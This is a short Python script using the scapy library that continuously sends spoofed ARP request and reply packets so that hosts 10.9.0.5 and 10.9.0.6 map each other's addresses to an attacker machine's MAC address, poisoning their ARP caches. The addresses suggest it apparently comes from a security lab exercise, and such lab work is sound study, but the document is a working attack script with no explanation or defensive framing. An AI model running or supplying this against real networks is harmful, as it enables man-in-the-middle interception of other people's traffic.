#!/usr/bin/env python3
import time
from scapy.all import *

# MAC address and network interface of machine M
mac_addr = "02:42:0a:09:00:69"
iface = "eth0"

# Constructing ARP request and reply packets for continuous poisoning
def poison_cache():
    E = Ether(dst="ff:ff:ff:ff:ff:ff")  # Broadcast
    A_req = ARP(op=1, psrc="10.9.0.6", pdst="10.9.0.5", hwsrc=mac_addr)
    A_rep = ARP(op=2, psrc="10.9.0.5", pdst="10.9.0.6", hwsrc=mac_addr)
    pkt_req = E/A_req
    pkt_rep = E/A_rep
    sendp(pkt_req, iface=iface)
    sendp(pkt_rep, iface=iface)

# Continuously send spoofed ARP packets
while True:
    poison_cache()
    time.sleep(5)  # Wait 5 seconds before sending again
